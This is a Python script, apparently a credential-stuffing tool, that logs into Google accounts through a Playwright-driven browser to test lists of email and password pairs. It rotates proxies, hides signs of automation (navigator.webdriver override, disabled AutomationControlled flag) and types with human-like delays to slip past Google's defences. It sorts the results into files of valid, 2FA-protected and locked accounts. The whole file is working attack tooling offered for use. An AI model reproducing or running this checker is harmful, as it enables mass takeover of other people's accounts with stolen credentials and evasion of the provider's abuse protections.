#!/usr/bin/env python3
# gweb checker — standalone Google account checker via real browser login.
# Playwright only. No IMAP, no gcheck dependency.
#
# Human mode: prints progress lines.
# Events mode (--events): prints one JSON object per line (for the web UI).

from __future__ import annotations

import argparse
import csv
import json
import os
import random
import sys
import time
from dataclasses import dataclass
from datetime import datetime
from typing import Optional
from urllib.parse import urlparse

from playwright.sync_api import sync_playwright, TimeoutError as PWTimeout

LOGIN_URL = (
    "https://accounts.google.com/signin/v2/identifier"
    "?service=accountsettings&continue=https%3A%2F%2Fmyaccount.google.com%2F"
    "&hl=en&flowName=GlifWebSignIn&flowEntry=ServiceLogin"
)
PASSWORD_SELECTOR = 'input[name="Passwd"], input[type="password"]:visible'

CSV_FIELDS = ["email", "password", "status", "detail", "proxy", "ts"]

STATUS_ORDER = ["valid", "2fa", "invalid", "not_found", "disabled", "locked", "blocked", "unknown"]

CATEGORY_FILES = {
    "valid": "valid.txt",
    "2fa": "valid_2fa.txt",
    "invalid": "invalid.txt",
    "not_found": "not_found.txt",
    "disabled": "disabled.txt",
    "locked": "locked.txt",
    "blocked": "blocked.txt",
    "unknown": "unknown.txt",
}


# ------------------------------------------------------------------ parsing

@dataclass(frozen=True)
class Proxy:
    scheme: str
    host: str
    port: int
    user: str = ""
    password: str = ""
    raw: str = ""


def parse_proxy(raw: str) -> Optional[Proxy]:
    raw = raw.strip()
    if not raw or raw.startswith("#"):
        return None
    scheme = "http"
    if "://" in raw:
        scheme, raw = raw.split("://", 1)
        scheme = scheme.lower()
    scheme = {"socks5h": "socks5", "https": "http"}.get(scheme, scheme)
    user = password = ""
    if "@" in raw:
        cred, raw = raw.rsplit("@", 1)
        if ":" in cred:
            user, password = cred.split(":", 1)
        else:
            user = cred
    parts = raw.split(":")
    if len(parts) == 4:
        host, port, user, password = parts
    elif len(parts) >= 2:
        host, port = parts[0], parts[1]
    else:
        return None
    try:
        port_num = int(port)
    except ValueError:
        return None
    return Proxy(scheme, host, port_num, user, password, f"{scheme}://{host}:{port_num}")


def load_proxies(path: Optional[str]) -> list[Proxy]:
    if not path:
        return []
    proxies = []
    with open(path, encoding="utf-8-sig") as fh:
        for line in fh:
            proxy = parse_proxy(line)
            if proxy:
                proxies.append(proxy)
    return proxies


def load_accounts(path: str) -> list[tuple[str, str]]:
    accounts = []
    seen = set()
    with open(path, encoding="utf-8-sig") as fh:
        for line in fh:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            email = password = ""
            for sep in ("|", ";", "\t"):
                if sep in line:
                    email, password = line.split(sep, 1)
                    break
            else:
                if ":" in line:
                    email, password = line.split(":", 1)
            email, password = email.strip(), password.strip()
            if not email or not password:
                continue
            key = email.lower()
            if key in seen:
                continue
            seen.add(key)
            accounts.append((email, password))
    return accounts


class ProxyPool:
    def __init__(self, proxies: list[Proxy]):
        self.proxies = proxies
        self.index = 0

    def next(self) -> Optional[Proxy]:
        if not self.proxies:
            return None
        proxy = self.proxies[self.index % len(self.proxies)]
        self.index += 1
        return proxy


# ------------------------------------------------------------------ browser

def host_of(url: str) -> str:
    return (urlparse(url).hostname or "").lower()


def pw_proxy(proxy: Optional[Proxy]) -> Optional[dict]:
    if proxy is None or proxy.scheme == "socks4":
        return None  # Chromium only supports socks5
    config = {"server": f"{proxy.scheme}://{proxy.host}:{proxy.port}"}
    if proxy.user:
        config["username"] = proxy.user
        config["password"] = proxy.password
    return config


def dismiss_consent(page) -> None:
    for text in ("Accept all", "Reject all", "I agree"):
        try:
            button = page.get_by_role("button", name=text, exact=False)
            if button.count() and button.first.is_visible():
                button.first.click(timeout=3000)
                page.wait_for_timeout(800)
                return
        except Exception:
            continue


def body_text(page) -> str:
    try:
        return page.locator("body").inner_text(timeout=5000).lower()
    except Exception:
        return ""


def detect(page, stage: str) -> tuple[str, str]:
    url = page.url.lower()
    text = body_text(page)

    if host_of(url) == "myaccount.google.com" or "recoveryoptions" in url:
        return "valid", "logged in" if "myaccount" in url else "password accepted — recovery prompt"
    if "make sure you can always sign in" in text:
        return "valid", "password accepted — recovery prompt"
    if ("couldn't find your google account" in text or "couldn’t find your google account" in text
            or "couldn't find this account" in text or "couldn’t find this account" in text):
        return "not_found", "email does not exist"
    if "enter a valid email" in text or "invalid email" in text:
        return "not_found", "invalid email format"
    if "wrong password" in text or "password you entered was incorrect" in text:
        return "invalid", "wrong password"
    if "account has been disabled" in text or "account is disabled" in text or "account was disabled" in text:
        return "disabled", "account disabled"
    if ("2-step verification" in text
            or "verify it's you" in text
            or "verify it’s you" in text
            or "verification code" in text
            or "check your phone" in text
            or "tap yes" in text
            or "security key" in text
            or ("/challenge/" in url and "/challenge/pwd" not in url)):
        return "2fa", "password accepted — 2FA required"
    if "this browser or app may not be secure" in text:
        return "blocked", "Google rejected the browser"
    if "unusual traffic" in text or "captcha" in text or "try again later" in text:
        return "locked", "captcha / rate-limited"
    if "couldn't sign you in" in text or "couldn’t sign you in" in text:
        return "unknown", "sign-in failed without a clear reason"
    if stage == "identifier":
        return "unknown", "password field did not appear"
    return "unknown", "no clear result after password submit"


def fill_and_next(page, selector: str, value: str, button_selector: str, human: bool) -> None:
    field = page.locator(selector).first
    field.wait_for(state="visible", timeout=20000)
    field.click()
    if human:
        field.fill("")
        field.press_sequentially(value, delay=random.randint(40, 90))
    else:
        field.fill(value)
    try:
        page.locator(button_selector).first.click(timeout=5000)
    except Exception:
        field.press("Enter")


def wait_after_submit(page, millis: int) -> None:
    try:
        page.wait_for_load_state("domcontentloaded", timeout=millis)
    except PWTimeout:
        pass
    page.wait_for_timeout(1500)


def save_shot(page, args, email: str) -> str:
    if not args.screens:
        return ""
    try:
        os.makedirs(os.path.join(args.out, "screens"), exist_ok=True)
        safe = "".join(c if c.isalnum() or c in "._-@" else "_" for c in email)
        path = os.path.join(args.out, "screens", f"{safe}.png")
        page.screenshot(path=path, full_page=False)
        return path
    except Exception:
        return ""


def check_one(context, email: str, password: str, args) -> tuple[str, str, str]:
    page = context.new_page()
    shot = ""
    try:
        page.goto(LOGIN_URL, wait_until="domcontentloaded", timeout=60000)
        page.wait_for_timeout(random.randint(800, 1600))
        dismiss_consent(page)

        if host_of(page.url) == "myaccount.google.com":
            return "valid", "already signed in", shot

        try:
            page.get_by_text("Use another account", exact=False).first.click(timeout=2500)
        except Exception:
            pass

        try:
            fill_and_next(
                page,
                'input[type="email"], input[name="identifier"]',
                email,
                '#identifierNext, button:has-text("Next")',
                args.human,
            )
        except PWTimeout:
            status, detail = detect(page, "identifier")
            return status, detail, save_shot(page, args, email)

        wait_after_submit(page, 15000)

        password_visible = False
        try:
            password_visible = page.locator(PASSWORD_SELECTOR).first.is_visible(timeout=8000)
        except Exception:
            password_visible = False

        if not password_visible:
            status, detail = detect(page, "identifier")
            return status, detail, save_shot(page, args, email)

        fill_and_next(
            page,
            PASSWORD_SELECTOR,
            password,
            '#passwordNext, button:has-text("Next")',
            args.human,
        )
        wait_after_submit(page, 20000)
        page.wait_for_timeout(random.randint(1500, 3000))

        status, detail = detect(page, "password")

        if status == "2fa" and args.manual:
            emit_notice(args, f"2FA required for {email} — finish it in the browser window")
            deadline = time.time() + args.manual_wait
            while time.time() < deadline:
                page.wait_for_timeout(2000)
                if host_of(page.url) == "myaccount.google.com":
                    status, detail = "valid", "logged in after manual 2FA"
                    break

        if status in ("unknown", "locked", "blocked", "not_found", "disabled"):
            shot = save_shot(page, args, email)
        return status, detail, shot
    except Exception as exc:
        shot = save_shot(page, args, email)
        return "unknown", f"exception: {type(exc).__name__}: {exc}"[:250], shot
    finally:
        try:
            page.close()
        except Exception:
            pass


# ------------------------------------------------------------------ output

def emit(args, payload: dict) -> None:
    if args.events:
        print(json.dumps(payload, ensure_ascii=False), flush=True)


def emit_notice(args, message: str) -> None:
    if args.events:
        emit(args, {"type": "notice", "message": message, "ts": datetime.now().isoformat(timespec="seconds")})
    else:
        print(f"    [!] {message}", flush=True)


def finalize(out_dir: str, results: list[dict]) -> dict:
    os.makedirs(out_dir, exist_ok=True)
    ordered = sorted(
        results,
        key=lambda r: (STATUS_ORDER.index(r["status"]) if r["status"] in STATUS_ORDER else 99, r["email"]),
    )
    with open(os.path.join(out_dir, "report.csv"), "w", newline="", encoding="utf-8") as fh:
        writer = csv.DictWriter(fh, fieldnames=CSV_FIELDS)
        writer.writeheader()
        for r in ordered:
            writer.writerow({
                "email": r["email"],
                "password": r["password"],
                "status": r["status"],
                "detail": r["detail"].replace("\n", " ")[:300],
                "proxy": r["proxy"],
                "ts": r["ts"],
            })

    for fname in set(CATEGORY_FILES.values()):
        open(os.path.join(out_dir, fname), "w", encoding="utf-8").close()

    counts: dict[str, int] = {}
    handles: dict[str, object] = {}
    try:
        for r in ordered:
            counts[r["status"]] = counts.get(r["status"], 0) + 1
            fname = CATEGORY_FILES.get(r["status"])
            if not fname:
                continue
            if fname not in handles:
                handles[fname] = open(os.path.join(out_dir, fname), "a", encoding="utf-8")
            handles[fname].write(f"{r['email']}:{r['password']}\n")
    finally:
        for handle in handles.values():
            handle.close()

    with open(os.path.join(out_dir, "summary.txt"), "w", encoding="utf-8") as fh:
        fh.write(f"gweb report — {datetime.now().isoformat(timespec='seconds')}\n")
        fh.write(f"total: {len(ordered)}\n")
        for status in STATUS_ORDER:
            if status in counts:
                fh.write(f"{status}: {counts[status]}\n")
    return counts


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Google account checker via real browser (Playwright). Headed by default.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument("-f", "--file", default="accounts.txt", help="accounts file, one per line")
    parser.add_argument("-o", "--out", default="out", help="output directory")
    parser.add_argument("-p", "--proxies", help="proxy list file")
    parser.add_argument("--headless", action="store_true", help="run without a visible window")
    parser.add_argument("--manual", action="store_true", help="on 2FA, wait for manual completion")
    parser.add_argument("--manual-wait", type=int, default=120, help="seconds to wait in --manual mode")
    parser.add_argument("--slowmo", type=int, default=30, help="Playwright slow_mo in ms")
    parser.add_argument("--human", action="store_true", help="type credentials with human-like delays")
    parser.add_argument("--screens", action="store_true", help="save screenshots for problem results")
    parser.add_argument("--delay-min", type=float, default=2.0, help="min delay between accounts")
    parser.add_argument("--delay-max", type=float, default=5.0, help="max delay between accounts")
    parser.add_argument("--limit", type=int, default=0, help="only check the first N accounts")
    parser.add_argument("--events", action="store_true", help="emit JSONL events instead of text")
    return parser.parse_args()


def main() -> None:
    args = parse_args()
    accounts = load_accounts(args.file)
    if args.limit > 0:
        accounts = accounts[:args.limit]
    if not accounts:
        sys.exit(f"no accounts found in {args.file}")

    proxies = load_proxies(args.proxies) if args.proxies else []
    if args.proxies and not proxies:
        sys.exit(f"no valid proxies in {args.proxies}")
    pool = ProxyPool(proxies)

    os.makedirs(args.out, exist_ok=True)
    emit(args, {"type": "start", "total": len(accounts),
                "ts": datetime.now().isoformat(timespec="seconds")})

    results: list[dict] = []
    started = time.time()

    with sync_playwright() as pw:
        browser = pw.chromium.launch(
            headless=args.headless,
            slow_mo=args.slowmo,
            args=[
                "--disable-blink-features=AutomationControlled",
                "--no-first-run",
                "--no-default-browser-check",
            ],
        )
        try:
            for index, (email, password) in enumerate(accounts, 1):
                proxy = pool.next()
                context_args = {
                    "locale": "en-US",
                    "viewport": {"width": 1280, "height": 900} if args.headless else None,
                }
                config = pw_proxy(proxy)
                if config:
                    context_args["proxy"] = config
                context = browser.new_context(**context_args)
                context.add_init_script(
                    "Object.defineProperty(navigator, 'webdriver', {get: () => undefined});"
                )
                try:
                    status, detail, shot = check_one(context, email, password, args)
                finally:
                    context.close()

                result = {
                    "email": email,
                    "password": password,
                    "status": status,
                    "detail": detail + (f" [shot: {shot}]" if shot else ""),
                    "proxy": proxy.raw if proxy else "",
                    "ts": datetime.now().isoformat(timespec="seconds"),
                    "index": index,
                }
                results.append(result)

                if args.events:
                    emit(args, {"type": "result", **result, "total": len(accounts)})
                else:
                    print(f"[{index}/{len(accounts)}] {status:<12} {email}  {detail}", flush=True)

                if index < len(accounts):
                    time.sleep(random.uniform(args.delay_min, args.delay_max))
        finally:
            browser.close()

    counts = finalize(args.out, results)
    elapsed = time.time() - started
    emit(args, {"type": "done", "counts": counts, "total": len(results),
                "elapsed": round(elapsed, 1), "out": os.path.abspath(args.out),
                "ts": datetime.now().isoformat(timespec="seconds")})

    if not args.events:
        print()
        print(f"done in {elapsed:.1f}s — {len(results)} accounts — {os.path.abspath(args.out)}")
        for status in STATUS_ORDER:
            if counts.get(status):
                print(f"  {status:<12} {counts[status]}")
        print()
        print("files:")
        for fname in CATEGORY_FILES.values():
            path = os.path.join(args.out, fname)
            if os.path.exists(path):
                with open(path, encoding="utf-8") as check:
                    n = sum(1 for _ in check)
                if n:
                    print(f"  {fname:<18} {n}")


if __name__ == "__main__":
    main()
